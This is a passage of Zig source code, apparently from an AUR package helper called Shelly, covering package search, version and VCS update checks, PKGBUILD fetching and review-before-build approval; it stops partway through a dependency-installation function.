const std = @import("std");
const builtin = @import("builtin");
const caller_io = @import("user_account").caller_io;
const trackReturnError = @import("diagnostics").captureError;
const diagnostics = @import("diagnostics");

const alpm_module = @import("../alpm/manager.zig");
const alpm_bindings = struct {
    pub const libalpm = @import("../alpm/types.zig");
};
const alpm_events = @import("../alpm/events.zig");
const pkgbuild_parser = @import("../pkgbuild/pkgbuild_parser.zig");
const pkgbuild_validation = @import("builder/pkgbuild_validation.zig");
const operation_api = @import("operation_context");
const ShellyBuildConfiguration = @import("shellybuild.zig").ShellyBuildConfiguration;
const package_builder = @import("builder/builder.zig");
const review_integrity = @import("review_integrity.zig");
const source_pgp_keyring = @import("../shared/source_pgp_keyring.zig");

pub const models = @import("models.zig");
pub const rpc = @import("rpc_client.zig");
pub const endpoints = @import("endpoints.zig");
pub const vcs = @import("vcs.zig");
pub const srcinfo = @import("srcinfo.zig");
pub const events = @import("events.zig");
pub const builder = @import("builder.zig");
pub const dependency_resolver = @import("dependency_resolver.zig");
pub const version = @import("version.zig");
pub const native_events = alpm_events;

const AlpmManager = alpm_module.Manager;
pub const ReverseDependencyOptions = alpm_module.ReverseDependencyOptions;
const TransFlag = alpm_bindings.libalpm.TransFlag;
const PkgbuildInfo = pkgbuild_parser.Pkgbuild;
const ParsedDependency = pkgbuild_parser.parsed_dep;
const ValidationFinding = pkgbuild_validation.ValidationFinding;
pub const PkgbuildValidation = pkgbuild_validation.PkgbuildValidation;
pub const validatePkgbuild = pkgbuild_validation.validatePkgbuild;
pub const validatePkgbuildInfo = pkgbuild_validation.validatePkgbuildInfo;
const max_file_size = 32 * 1024 * 1024;
const requireReviewInputs = review_integrity.requireReviewInputs;
const requireReviewedFile = review_integrity.requireReviewedFile;
const pathIsInside = review_integrity.pathIsInside;
const reviewDigest = review_integrity.reviewDigest;

pub const InitOptions = struct {
    /// Skip equal-version target builds and archive reinstalls during installation.
    needed: bool = false,
    config_path: ?[]const u8 = null,
    root: bool = false,
    use_temp_path: bool = false,
    use_chroot: bool = false,
    /// Use the CLI's native isolated coordinator; requires build_command.
    use_isolated: bool = false,
    chroot_path: []const u8 = "/var/lib/shelly/chroot",
    temp_path: ?[]const u8 = null,
    show_hidden_packages: bool = false,
    check: ?bool = null,
    sign: ?bool = null,
    cache_root: ?[]const u8 = null,
    aur_git_base_url: []const u8 = "https://aur.archlinux.org",
    makepkg_command: ?[]const u8 = null,
    /// Path to the Shelly CLI used to execute reviewed builds as the original
    /// non-root caller of an elevated install or upgrade operation.
    build_command: ?[]const u8 = null,
    /// Overrides both configuration lookup paths as a pair. This is primarily
    /// useful to isolate embedded callers and tests from host policy; absent
    /// files at either path still mean "no override".
    shellybuild_configuration_paths: ?ShellyBuildConfigurationPaths = null,
    operation_context: ?*operation_api.OperationContext = null,
    /// Package names to ignore during the upgrade without modifying pacman.conf.
    ignore_packages: ?[]const []const u8 = null,
};

pub const ShellyBuildConfigurationPaths = struct {
    system: []const u8,
    user: []const u8,
};

pub const PkgbuildDiffRequest = struct {
    package_name: []const u8,
    old_pkgbuild: []const u8,
    new_pkgbuild: []const u8,
    warnings: []const ValidationFinding,
    source_files: *const std.StringHashMap([]const u8),
};

pub const PkgbuildApprovalHandler = struct {
    function: *const fn (data: ?*anyopaque, request: PkgbuildDiffRequest) bool,
    data: ?*anyopaque = null,
};

const PreparedPackage = struct {
    package_name: []u8,
    package_base: []u8,
    cache_path: []u8,
    pkgbuild_path: []u8,
    previous_commit: []u8,
    target_commit: []u8,
    old_pkgbuild: []u8,
    new_pkgbuild: []u8,
    digest: [std.crypto.hash.sha2.Sha256.digest_length]u8,
    info: PkgbuildInfo,
    dependency_metadata: ?srcinfo.DependencyMetadata = null,
    validation_results: PkgbuildValidation,

    fn deinit(self: *PreparedPackage, allocator: std.mem.Allocator) void {
        if (self.dependency_metadata) |*metadata| metadata.deinit(allocator);
        self.validation_results.deinit(allocator);
        self.info.deinit(allocator);
        allocator.free(self.package_name);
        allocator.free(self.package_base);
        allocator.free(self.cache_path);
        allocator.free(self.pkgbuild_path);
        allocator.free(self.previous_commit);
        allocator.free(self.target_commit);
        allocator.free(self.old_pkgbuild);
        allocator.free(self.new_pkgbuild);
        self.* = undefined;
    }
};

fn dependencyPlanningInfo(prepared: *const PreparedPackage) PkgbuildInfo {
    var info = prepared.info;
    if (prepared.dependency_metadata) |metadata| {
        info.depends = metadata.depends;
        info.make_depends = metadata.make_depends;
        info.check_depends = metadata.check_depends;
        info.opt_depends = metadata.opt_depends;
        info.parsed_depends = metadata.parsed_depends;
        info.parsed_make_depends = metadata.parsed_make_depends;
        info.parsed_check_depends = metadata.parsed_check_depends;
    }
    return info;
}

fn dependencyOptionalValues(prepared: *const PreparedPackage) []const []const u8 {
    if (prepared.dependency_metadata) |metadata| return metadata.opt_depends;
    return prepared.info.opt_depends orelse &.{};
}

const ApprovedReview = struct {
    commit: []u8,
    digest: [std.crypto.hash.sha2.Sha256.digest_length]u8,
};

/// Decisions belong to one upgrade, including any dependency installs it starts.
const UpgradeReviews = struct {
    declined: std.StringHashMap(void),
    skipped: std.ArrayList([]const u8) = .empty,

    fn init(allocator: std.mem.Allocator) UpgradeReviews {
        return .{
            .declined = std.StringHashMap(void).init(allocator),
        };
    }

    fn deinit(self: *UpgradeReviews) void {
        var keys = self.declined.keyIterator();
        while (keys.next()) |key| self.declined.allocator.free(key.*);
        for (self.skipped.items) |key| self.declined.allocator.free(key);
        self.skipped.deinit(self.declined.allocator);
        self.declined.deinit();
    }

    fn decline(self: *UpgradeReviews, package_base: []const u8) !void {
        if (self.declined.contains(package_base)) return;
        const name = try self.declined.allocator.dupe(u8, package_base);
        errdefer self.declined.allocator.free(name);
        try self.declined.put(name, {});
    }
};

pub const InstalledSnapshot = struct {
    name: []const u8,
    version: []const u8,
    explicit: bool,
};

pub fn applyInstalledState(
    allocator: std.mem.Allocator,
    packages: []models.Package,
    installed: []const InstalledSnapshot,
) !void {
    for (packages) |*package| {
        for (installed) |local| {
            if (!std.mem.eql(u8, package.name, local.name)) continue;
            const owned_version = try allocator.dupe(u8, local.version);
            allocator.free(package.version);
            package.version = owned_version;
            package.explicit = local.explicit;
            break;
        }
    }
}

pub fn collectVersionUpdates(
    allocator: std.mem.Allocator,
    installed: []const InstalledSnapshot,
    aur_packages: []const models.Package,
) ![]models.Update {
    var updates: std.ArrayList(models.Update) = .empty;
    errdefer {
        for (updates.items) |*update| update.deinit(allocator);
        updates.deinit(allocator);
    }
    for (aur_packages) |package| {
        for (installed) |local| {
            if (!std.mem.eql(u8, package.name, local.name)) continue;
            const remote_version = try allocator.dupeSentinel(u8, package.version, 0);
            defer allocator.free(remote_version);
            const local_version = try allocator.dupeSentinel(u8, local.version, 0);
            defer allocator.free(local_version);
            // Match pacman, including versions with an empty epoch emitted by
            // older native builders, so equal versions do not trigger rebuilds.
            if (AlpmManager.compare_package_versions(remote_version, local_version) <= 0) break;
            try updates.append(allocator, try models.Update.init(
                allocator,
                package.name,
                local.version,
                package.version,
                package.url orelse "",
                package.package_base,
                package.description orelse "",
            ));
            break;
        }
    }
    return updates.toOwnedSlice(allocator);
}

const vcs_metadata_update_warning = "The package operation completed, but VCS version metadata could not be updated for the requested package. Future update checks may be incomplete.";

pub const Manager = struct {
    const Self = @This();

    const VcsChange = enum { upsert, remove };

    allocator: std.mem.Allocator,
    environ: std.process.Environ,
    alpm: *AlpmManager,
    aur_client: rpc.Client,
    dispatcher: events.Dispatcher,
    vcs_store: vcs.Store,
    /// Packages this instance intentionally changed, applied on top of the
    /// freshest on-disk store when saving. Read-only checks leave this empty
    /// so they never rewrite (and revert) a concurrent writer's entries.
    vcs_changes: std.StringHashMap(VcsChange),
    vcs_store_dirty: bool = false,
    pkgbase_cache: std.StringHashMap([]u8),
    bin_variant_cache: std.StringHashMap(?[]u8),
    currently_installing_dependencies: std.StringHashMap(void),
    approved_pkgbuild_reviews: std.StringHashMap(ApprovedReview),
    cache_root: []u8,
    aur_git_base_url: []u8,
    makepkg_command: ?[]u8,
    build_command: ?[]u8,
    config_path: ?[:0]u8 = null,
    shellybuild_config: *ShellyBuildConfiguration,
    vcs_store_path: []u8,
    chroot_path: []u8,
    use_chroot: bool,
    use_isolated: bool = false,
    needed: bool = false,
    ignore_packages: []const []const u8,
    no_check: bool,
    sign: bool,
    sign_key: ?[]const u8,
    skip_optional_dependency_prompt: bool = false,
    pkgbuild_approval_handler: ?PkgbuildApprovalHandler = null,
    operation_context: ?*operation_api.OperationContext = null,
    preparation_diagnostic: ?review_integrity.Diagnostic = null,
    upgrade_reviews: ?*UpgradeReviews = null,
    operation_depth: usize = 0,
    availability_error_generation: usize = 0,
    package_error_generation: usize = 0,

    pub fn init(
        allocator: std.mem.Allocator,
        environ: std.process.Environ,
        options: InitOptions,
    ) !*Self {
        if (options.use_isolated) {
            if (options.use_chroot or options.makepkg_command != null) return error.ConflictingBuildModes;
            if (options.build_command == null) return error.IsolatedBuildCommandRequired;
        }
        const temporary_root = if (options.use_temp_path) options.temp_path else null;
        const alpm = try AlpmManager.init(allocator, environ, .{
            .config_path = options.config_path,
            .use_root = options.root,
            .temp_root_path = temporary_root,
            .ignore_packages = options.ignore_packages,
        });
        errdefer alpm.deinit();
        const ignore_names = options.ignore_packages orelse &.{};
        const config_allocator = alpm.config.arena.allocator();
        const owned_ignore_names = try config_allocator.alloc([]const u8, ignore_names.len);
        for (ignore_names, owned_ignore_names) |name, *owned_name| {
            owned_name.* = try config_allocator.dupe(u8, name);
        }
        const shellybuild_config = if (options.use_chroot or options.makepkg_command != null)
            try ShellyBuildConfiguration.initFromBuffers(allocator, null, null)
        else if (options.shellybuild_configuration_paths) |paths|
            try ShellyBuildConfiguration.initFromPaths(
                alpm.io(),
                allocator,
                paths.system,
                paths.user,
            )
        else
            try ShellyBuildConfiguration.init(alpm.io(), allocator, environ);
        errdefer shellybuild_config.deinit();
        if (options.use_isolated and (options.sign orelse shellybuild_config.package.sign))
            return error.IsolatedSigningUnsupported;
        const cache_home = try resolveXdgHome(allocator, alpm.io(), environ, "XDG_CACHE_HOME", ".cache");
        defer allocator.free(cache_home);
        const data_home = try resolveXdgHome(allocator, alpm.io(), environ, "XDG_DATA_HOME", ".local/share");
        defer allocator.free(data_home);
        const cache_root = if (options.cache_root) |path|
            try allocator.dupe(u8, path)
        else
            try std.fs.path.join(allocator, &.{ cache_home, "Shelly" });
        errdefer allocator.free(cache_root);
        const aur_git_base_url = try endpoints.normalizeBase(allocator, options.aur_git_base_url);
        errdefer allocator.free(aur_git_base_url);
        const aur_rpc_url = try endpoints.rpcUrl(allocator, aur_git_base_url);
        defer allocator.free(aur_rpc_url);
        const makepkg_command = if (options.makepkg_command) |command|
            try allocator.dupe(u8, command)
        else
            null;
        errdefer if (makepkg_command) |command| allocator.free(command);
        const build_command = if (options.build_command) |command|
            try allocator.dupe(u8, command)
        else
            null;
        errdefer if (build_command) |command| allocator.free(command);
        const config_path = if (options.config_path) |path|
            try std.Io.Dir.cwd().realPathFileAlloc(alpm.io(), path, allocator)
        else
            null;
        errdefer if (config_path) |path| allocator.free(path);
        const vcs_store_path = try std.fs.path.join(allocator, &.{ data_home, "Shelly", "vcs.json" });
        errdefer allocator.free(vcs_store_path);
        const chroot_path = try allocator.dupe(u8, options.chroot_path);
        errdefer allocator.free(chroot_path);

        try caller_io.makePath(allocator, alpm.io(), environ, cache_root);
        if (options.show_hidden_packages and !alpm.show_hidden_packages) _ = alpm.toggle_hidden_packages();

        const self = try allocator.create(Self);
        errdefer allocator.destroy(self);
        self.* = .{
            .allocator = allocator,
            .environ = environ,
            .alpm = alpm,
            .aur_client = try rpc.Client.init(allocator, alpm.io(), aur_rpc_url),
            .dispatcher = events.Dispatcher.init(allocator),
            .vcs_store = vcs.Store.init(allocator),
            .vcs_changes = std.StringHashMap(VcsChange).init(allocator),
            .pkgbase_cache = std.StringHashMap([]u8).init(allocator),
            .bin_variant_cache = std.StringHashMap(?[]u8).init(allocator),
            .currently_installing_dependencies = std.StringHashMap(void).init(allocator),
            .approved_pkgbuild_reviews = std.StringHashMap(ApprovedReview).init(allocator),
            .cache_root = cache_root,
            .aur_git_base_url = aur_git_base_url,
            .makepkg_command = makepkg_command,
            .build_command = build_command,
            .config_path = config_path,
            .shellybuild_config = shellybuild_config,
            .vcs_store_path = vcs_store_path,
            .chroot_path = chroot_path,
            .use_chroot = options.use_chroot,
            .use_isolated = options.use_isolated,
            .needed = options.needed,
            .ignore_packages = owned_ignore_names,
            .no_check = !(options.check orelse if (options.use_chroot or options.makepkg_command != null)
                false
            else
                shellybuild_config.build.check),
            .sign = options.sign orelse if (options.use_chroot or options.makepkg_command != null)
                false
            else
                shellybuild_config.package.sign,
            .sign_key = shellybuild_config.package.sign_key,
            .operation_context = options.operation_context,
        };
        self.vcs_store.loadFile(self.io(), self.vcs_store_path) catch {};
        self.importOtherAurHelperCaches() catch {};
        return self;
    }

    pub fn deinit(self: *Self) void {
        if (self.preparation_diagnostic) |*diagnostic| diagnostic.deinit();
        const allocator = self.allocator;
        if (self.vcs_store_dirty) self.saveVcsStore() catch {};
        self.clearVcsChanges();
        self.vcs_changes.deinit();
        self.vcs_store.deinit();
        var package_bases = self.pkgbase_cache.iterator();
        while (package_bases.next()) |entry| {
            allocator.free(entry.key_ptr.*);
            allocator.free(entry.value_ptr.*);
        }
        self.pkgbase_cache.deinit();
        var bin_variants = self.bin_variant_cache.iterator();
        while (bin_variants.next()) |entry| {
            allocator.free(entry.key_ptr.*);
            if (entry.value_ptr.*) |value| allocator.free(value);
        }
        self.bin_variant_cache.deinit();
        var installing = self.currently_installing_dependencies.keyIterator();
        while (installing.next()) |key| allocator.free(key.*);
        self.currently_installing_dependencies.deinit();
        var approved = self.approved_pkgbuild_reviews.iterator();
        while (approved.next()) |entry| {
            allocator.free(entry.key_ptr.*);
            allocator.free(entry.value_ptr.commit);
        }
        self.approved_pkgbuild_reviews.deinit();
        self.dispatcher.deinit();
        self.aur_client.deinit();
        self.shellybuild_config.deinit();
        self.alpm.deinit();
        allocator.free(self.cache_root);
        allocator.free(self.aur_git_base_url);
        if (self.makepkg_command) |command| allocator.free(command);
        if (self.build_command) |command| allocator.free(command);
        if (self.config_path) |path| allocator.free(path);
        allocator.free(self.vcs_store_path);
        allocator.free(self.chroot_path);
        allocator.destroy(self);
    }

    pub fn io(self: *Self) std.Io {
        return self.alpm.io();
    }

    fn usesOfficialAur(self: *const Self) bool {
        return endpoints.isOfficialBase(self.aur_git_base_url);
    }

    /// Borrows a shared context and forwards it to nested ALPM and HTTP work.
    pub fn setOperationContext(self: *Self, context: ?*operation_api.OperationContext) void {
        self.operation_context = context;
        self.alpm.setOperationContext(context);
        self.aur_client.setOperationContext(context);
    }

    pub fn alpmDispatcher(self: *Self) *alpm_events.Dispatcher {
        return &self.alpm.dispatcher;
    }

    pub fn addAlpmProgressHandler(self: *Self, handler: alpm_events.Handler(alpm_events.ProgressArgs).T) !usize {
        return self.alpm.dispatcher.addProgressHandler(handler);
    }

    pub fn removeAlpmProgressHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeProgressHandler(index);
    }

    pub fn addAlpmQuestionHandler(self: *Self, handler: alpm_events.Handler(alpm_events.QuestionArgs).T) !usize {
        return self.alpm.dispatcher.addQuestionHandler(handler);
    }

    pub fn removeAlpmQuestionHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeQuestionHandler(index);
    }

    pub fn addAlpmErrorHandler(self: *Self, handler: alpm_events.Handler(alpm_events.ErrorArgs).T) !usize {
        return self.alpm.dispatcher.addErrorHandler(handler);
    }

    pub fn removeAlpmErrorHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeErrorHandler(index);
    }

    pub fn addAlpmInformationalHandler(self: *Self, handler: alpm_events.Handler(alpm_events.InformationalArgs).T) !usize {
        return self.alpm.dispatcher.addInformationalHandler(handler);
    }

    pub fn removeAlpmInformationalHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeInformationalHandler(index);
    }

    pub fn addAlpmScriptletHandler(self: *Self, handler: alpm_events.Handler(alpm_events.ScriptletArgs).T) !usize {
        return self.alpm.dispatcher.addScriptletHandler(handler);
    }

    pub fn removeAlpmScriptletHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeScriptletHandler(index);
    }

    pub fn addAlpmHookHandler(self: *Self, handler: alpm_events.Handler(alpm_events.HookArgs).T) !usize {
        return self.alpm.dispatcher.addHookHandler(handler);
    }

    pub fn removeAlpmHookHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeHookHandler(index);
    }

    pub fn addAlpmPacnewHandler(self: *Self, handler: alpm_events.Handler(alpm_events.PacnewArgs).T) !usize {
        return self.alpm.dispatcher.addPacnewHandler(handler);
    }

    pub fn removeAlpmPacnewHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removePacnewHandler(index);
    }

    pub fn addAlpmPacsaveHandler(self: *Self, handler: alpm_events.Handler(alpm_events.PacsaveArgs).T) !usize {
        return self.alpm.dispatcher.addPacsaveHandler(handler);
    }

    pub fn removeAlpmPacsaveHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removePacsaveHandler(index);
    }

    pub fn addAlpmReplacesHandler(self: *Self, handler: alpm_events.Handler(alpm_events.ReplacesArgs).T) !usize {
        return self.alpm.dispatcher.addReplacesHandler(handler);
    }

    pub fn removeAlpmReplacesHandler(self: *Self, index: usize) void {
        self.alpm.dispatcher.removeReplacesHandler(index);
    }

    pub fn respondToAlpmQuestion(self: *Self, response: alpm_events.QuestionResponse) void {
        self.alpm.dispatcher.respond(self.io(), response);
    }

    pub fn setPkgbuildApprovalHandler(self: *Self, handler: ?PkgbuildApprovalHandler) void {
        self.pkgbuild_approval_handler = handler;
    }

    pub fn getInstalledPackages(self: *Self) ![]models.Package {
        return self.getInstalledPackagesWithReverseDependencies(.{
            .required_by = true,
            .optional_for = true,
        });
    }

    pub fn getInstalledPackagesWithReverseDependencies(
        self: *Self,
        reverse_dependencies: ReverseDependencyOptions,
    ) ![]models.Package {
        var operation_scope = OperationScope.init(self, .search, null);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        const foreign = try self.alpm.get_foreign_packages();
        defer alpm_bindings.libalpm.OwnedPackage.deinitSlice(self.allocator, foreign);
        var names: std.ArrayList([]const u8) = .empty;
        defer names.deinit(self.allocator);
        var installed: std.ArrayList(InstalledSnapshot) = .empty;
        defer installed.deinit(self.allocator);
        for (foreign) |package| {
            const name = package.name() orelse continue;
            try names.append(self.allocator, name);
            try installed.append(self.allocator, .{
                .name = name,
                .version = package.version() orelse "",
                .explicit = package.install_reason() == .Explicit,
            });
        }
        var response = try self.aur_client.getInfo(names.items);
        errdefer response.deinit(self.allocator);
        try applyInstalledState(self.allocator, response.results, installed.items);
        try self.applyLocalReverseDependencies(response.results, reverse_dependencies);
        self.allocator.free(response.response_type);
        if (response.error_message) |message| self.allocator.free(message);
        return response.results;
    }

    pub fn searchPackages(self: *Self, query: []const u8) ![]models.Package {
        var operation_scope = OperationScope.init(self, .search, query);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        var search_response = try self.aur_client.search(query);
        defer search_response.deinit(self.allocator);
        std.mem.sort(models.Package, search_response.results, {}, struct {
            fn lessThan(_: void, lhs: models.Package, rhs: models.Package) bool {
                return lhs.popularity > rhs.popularity;
            }
        }.lessThan);
        const count = @min(search_response.results.len, 100);
        if (count == 0) return self.allocator.alloc(models.Package, 0);
        const names = try self.allocator.alloc([]const u8, count);
        defer self.allocator.free(names);
        for (search_response.results[0..count], names) |package, *name| name.* = package.name;
        var info_response = try self.aur_client.getInfo(names);
        errdefer info_response.deinit(self.allocator);
        try self.applyLocalReverseDependencies(info_response.results, .{
            .required_by = true,
            .optional_for = true,
        });
        self.allocator.free(info_response.response_type);
        if (info_response.error_message) |message| self.allocator.free(message);
        return info_response.results;
    }

    fn applyLocalReverseDependencies(
        self: *Self,
        packages: []models.Package,
        reverse_dependencies: ReverseDependencyOptions,
    ) !void {
        if (!reverse_dependencies.required_by and !reverse_dependencies.optional_for) return;
        for (packages) |*package| {
            const name_z = try self.allocator.dupeSentinel(u8, package.name, 0);
            defer self.allocator.free(name_z);
            if (!self.alpm.is_package_installed(name_z)) continue;
            var local_package = try self.alpm.get_single_installed_package(name_z) orelse continue;
            defer local_package.deinit(self.allocator);
            if (reverse_dependencies.required_by)
                package.required_by = try local_package.owned_required_by(self.allocator);
            if (reverse_dependencies.optional_for)
                package.optional_for = try local_package.owned_optional_for(self.allocator);
        }
    }

    pub fn getPackagesNeedingUpdate(self: *Self, check_devel: bool) ![]models.Update {
        var operation_scope = OperationScope.init(self, .search, null);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        const foreign = try self.alpm.get_foreign_packages();
        defer alpm_bindings.libalpm.OwnedPackage.deinitSlice(self.allocator, foreign);
        var names: std.ArrayList([]const u8) = .empty;
        defer names.deinit(self.allocator);
        var installed: std.ArrayList(InstalledSnapshot) = .empty;
        defer installed.deinit(self.allocator);
        for (foreign) |package| {
            const name = package.name() orelse continue;
            if (self.alpm.show_hidden_packages and containsConst(self.ignore_packages, name)) {
                continue;
            }
            try names.append(self.allocator, name);
            try installed.append(self.allocator, .{
                .name = name,
                .version = package.version() orelse "",
                .explicit = package.install_reason() == .Explicit,
            });
        }
        var response = try self.aur_client.getInfo(names.items);
        defer response.deinit(self.allocator);
        try rpc.validateInfoResponse(&response);
        const base_updates = try collectVersionUpdates(self.allocator, installed.items, response.results);
        if (!check_devel) return base_updates;

        var updates: std.ArrayList(models.Update) = .fromOwnedSlice(base_updates);
        errdefer {
            for (updates.items) |*update| update.deinit(self.allocator);
            updates.deinit(self.allocator);
        }
        var candidates: std.ArrayList(VcsCheckCandidate) = .empty;
        defer {
            for (candidates.items) |*candidate| candidate.deinit(self.allocator);
            candidates.deinit(self.allocator);
        }
        for (installed.items, 0..) |local, installed_index| {
            if (!isVcsPackage(local.name) or containsUpdate(updates.items, local.name)) continue;
            // Stored VCS revisions do not establish continued publication.
            if (findPackage(response.results, local.name) == null) continue;
            const stored = self.vcs_store.get(local.name);
            if (stored.len != 0) {
                var candidate = try VcsCheckCandidate.init(
                    self.allocator,
                    local.name,
                    installed_index,
                    stored,
                    null,
                );
                candidates.append(self.allocator, candidate) catch |err| {
                    candidate.deinit(self.allocator);
                    return err;
                };
                continue;
            }

            const entries = self.getVcsSourceEntries(local.name) catch continue;
            const owned_entries = entries orelse continue;
            var candidate = VcsCheckCandidate.init(
                self.allocator,
                local.name,
                installed_index,
                owned_entries,
                owned_entries,
            ) catch |err| {
                vcs.deinitEntries(self.allocator, owned_entries);
                return err;
            };
            candidates.append(self.allocator, candidate) catch |err| {
                candidate.deinit(self.allocator);
                return err;
            };
        }

        runVcsChecksConcurrently(self.io(), self.environ, candidates.items, .{
            .function = fetchRemoteSha,
        });

        var vcs_store_changed = false;
        for (candidates.items) |*candidate| {
            if (candidate.first_seen) {
                const local = installed.items[candidate.installed_index];
                candidate.needs_update = firstSeenVcsNeedsUpdate(local.version, candidate.remote_shas);
                if (!candidate.needs_update) {
                    const entries = candidate.owned_entries.?;
                    for (entries, candidate.remote_shas) |*entry, *remote_sha| {
                        const sha = remote_sha.slice();
                        if (sha.len == 0) continue;
                        const owned_sha = try self.allocator.dupe(u8, sha);
                        self.allocator.free(entry.commit_sha);
                        entry.commit_sha = owned_sha;
                    }
                    try self.vcs_store.set(candidate.package_name, entries);
                    try self.markVcsUpsert(candidate.package_name);
                    vcs_store_changed = true;
                    continue;
                }
            }
            if (try backfillMissingVcsBaselines(&self.vcs_store, candidate)) {
                try self.markVcsUpsert(candidate.package_name);
                vcs_store_changed = true;
            }
            if (!candidate.needs_update) continue;
            const local = installed.items[candidate.installed_index];
            const metadata = findPackage(response.results, local.name);
            try updates.append(self.allocator, try models.Update.init(
                self.allocator,
                local.name,
                local.version,
                "latest-commit",
                if (metadata) |package| package.url orelse "" else "",
                if (metadata) |package| package.package_base else local.name,
                if (metadata) |package| package.description orelse "" else "",
            ));
        }
        if (vcs_store_changed) self.saveVcsStore() catch {};
        return updates.toOwnedSlice(self.allocator);
    }

    pub fn updatePackages(self: *Self, package_names: []const []const u8) !void {
        var operation_scope = OperationScope.init(self, .update, if (package_names.len == 1) package_names[0] else null);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        var reviews = UpgradeReviews.init(self.allocator);
        defer reviews.deinit();
        const previous_reviews = self.upgrade_reviews;
        self.upgrade_reviews = &reviews;
        defer self.upgrade_reviews = previous_reviews;
        defer self.reportUpgradeSkips(&reviews);
        try self.checkCancelled();
        const message = try std.mem.join(self.allocator, ", ", package_names);
        defer self.allocator.free(message);
        const text = try std.fmt.allocPrint(self.allocator, "Updating {d} packages: {s}", .{ package_names.len, message });
        defer self.allocator.free(text);
        self.raiseInfo(.informational_output, null, text, null, null);
        var result = try self.installPackagesImpl(package_names);
        defer result.deinit(self.allocator);

        if (result.failures.len > 0) {
            self.reportPackageFailures(result.failures);
            return error.BuildFailed;
        }
    }

    pub fn fetchPkgbuild(self: *Self, package_name: []const u8) !?[]u8 {
        var operation_scope = OperationScope.init(self, .download, package_name);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        if (!self.usesOfficialAur()) return self.fetchPkgbuildFromCheckout(package_name);
        const package_base = try self.resolvePkgbase(package_name);
        const message = try std.fmt.allocPrint(self.allocator, "Fetching PKGBUILD for {s} ({s})", .{ package_name, package_base });
        defer self.allocator.free(message);
        self.raiseInfo(.informational_output, package_name, message, null, null);
        return self.aur_client.fetchPkgbuild(package_base) catch |err| switch (err) {
            error.Cancelled, error.OutOfMemory => return err,
            else => null,
        };
    }

    pub const PreviewPkgbuildReview = struct {
        content: []u8,
        review: @import("builder/pkgbuild_review.zig").PreparedPkgbuildReview,

        pub fn deinit(self: *PreviewPkgbuildReview, allocator: std.mem.Allocator) void {
            self.review.deinit();
            allocator.free(self.content);
        }
    };

    /// Preview-only review of an already fetched Atoll checkout.
    pub fn reviewCachedPkgbuild(self: *Self, package_name: []const u8) !PreviewPkgbuildReview {
        if (!std.mem.eql(u8, self.aur_git_base_url, "https://atoll.seafoam-labs.org"))
            return error.PkgbuildPreviewScanRequiresAtoll;
        try self.checkCancelled();
        const package_base = try self.resolveCachedPkgbase(package_name);
        defer self.allocator.free(package_base);
        const directory = try self.cachePath(package_base);
        defer self.allocator.free(directory);
        if (!try self.checkoutOriginMatchesBase(directory, package_base))
            return error.AurGitCheckoutFailed;
        const path = try std.fs.path.join(self.allocator, &.{ directory, "PKGBUILD" });
        defer self.allocator.free(path);
        const content = try std.Io.Dir.cwd().readFileAlloc(self.io(), path, self.allocator, .limited(max_file_size));
        errdefer self.allocator.free(content);
        var info = try (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .io = self.io(),
            .selected_package_name = package_name,
            .package_carch = self.shellybuild_config.build.carch,
        }).parser_content(content, directory);
        defer info.deinit(self.allocator);
        var review = try @import("builder/pkgbuild_review.zig").preparePkgbuildReview(
            self.allocator,
            self.io(),
            directory,
            content,
            &.{info},
        );
        errdefer review.deinit();
        try review.verifyCurrent(self.allocator, self.io(), path, directory);
        return .{ .content = content, .review = review };
    }

    /// Fetches a PKGBUILD for custom bases by cloning or updating `{base}/{pkgbase}.git`.
    fn fetchPkgbuildFromCheckout(self: *Self, package_name: []const u8) !?[]u8 {
        const package_base = (try self.resolveCustomPkgbase(package_name)) orelse return null;
        const message = try std.fmt.allocPrint(self.allocator, "Fetching PKGBUILD for {s} ({s})", .{ package_name, package_base });
        defer self.allocator.free(message);
        self.raiseInfo(.informational_output, package_name, message, null, null);
        if (!(try self.downloadPackageBase(package_base))) {
            const cache_path = try self.cachePath(package_base);
            defer self.allocator.free(cache_path);
            const git_dir = try std.fs.path.join(self.allocator, &.{ cache_path, ".git" });
            defer self.allocator.free(git_dir);
            const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
            defer self.allocator.free(pkgbuild_path);
            // A checkout without a PKGBUILD failed retrieval, not the clone.
            if (std.Io.Dir.cwd().statFile(self.io(), git_dir, .{})) |_| {
                _ = std.Io.Dir.cwd().statFile(self.io(), pkgbuild_path, .{}) catch
                    return error.AurPkgbuildMissing;
            } else |_| {}
            return error.AurGitCheckoutFailed;
        }
        const cache_path = try self.cachePath(package_base);
        defer self.allocator.free(cache_path);
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        defer self.allocator.free(pkgbuild_path);
        return std.Io.Dir.cwd().readFileAlloc(self.io(), pkgbuild_path, self.allocator, .limited(max_file_size)) catch
            return error.AurPkgbuildMissing;
    }

    /// Resolves the package base for custom bases via cache or RPC lookup.
    fn resolveCustomPkgbase(self: *Self, package_name: []const u8) !?[]const u8 {
        return self.resolvePkgbase(package_name) catch |err| switch (err) {
            error.AurPackageNotFound => null,
            else => return err,
        };
    }

    pub fn installDependenciesOnly(self: *Self, package_name: []const u8, include_make_dependencies: bool) !void {
        if (self.use_isolated) return error.IsolatedDependencyOnlyUnsupported;
        var operation_scope = OperationScope.init(self, .install, package_name);
        operation_scope.attach();
        defer operation_scope.finish(.success);
        errdefer operation_scope.fail();
        try self.checkCancelled();
        self.raisePackageProgress(.aur_download_start, package_name, 1, 1, "Downloading PKGBUILD to analyze dependencies");
        var prepared = try self.prepareRequiredPackageForBuild(package_name, null);
        defer prepared.deinit(self.allocator);
